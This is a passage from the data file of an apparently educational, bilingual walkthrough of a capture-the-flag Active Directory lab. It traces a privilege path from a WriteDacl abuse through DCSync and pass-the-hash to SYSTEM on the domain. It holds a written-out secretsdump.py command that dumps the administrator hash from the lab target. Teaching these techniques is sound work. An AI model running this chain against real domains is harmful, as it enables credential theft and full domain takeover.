          { nota: { es: 'BloodHound: Exchange Windows Permissions tiene WriteDacl sobre el dominio, y svc-alfresco es miembro indirecto.', en: 'BloodHound: Exchange Windows Permissions has WriteDacl over the domain, and svc-alfresco is an indirect member.' }, cae: ['grupo'] },
          { nota: { es: 'Se añaden privilegios de replicación (DCSync).', en: 'Replication privileges (DCSync) are added.' }, cae: ['dominio'] },
        ],
      },
      {
        nombre: { es: 'DCSync', en: 'DCSync' },
        texto: { es: 'Con permiso de replicación, el dominio entrega el hash del administrador.', en: 'With replication rights, the domain hands over the administrator hash.' },
        terminal: [{ c: 'secretsdump.py htb.local/svc-alfresco:password@10.10.10.161 -just-dc-user Administrator', ve: ['admin'], cae: ['admin'] }],
      },
      {
        nombre: { es: 'Pass-the-Hash', en: 'Pass-the-Hash' },
        texto: { es: 'El hash vale tanto como la contraseña: con psexec.py da una shell con el máximo privilegio.', en: 'The hash is as good as the password: with psexec.py it gives a shell with the highest privilege.' },
        terminal: [{ nota: { es: 'psexec.py con el hash NTLM del administrador: shell como NT AUTHORITY\\SYSTEM.', en: 'psexec.py with the NTLM hash of the administrator: shell as NT AUTHORITY\\SYSTEM.' }, ve: ['system'], cae: ['system'] }],
      },
    ],
    final: { es: 'Dominio comprometido', en: 'Domain compromised' },
  },
};
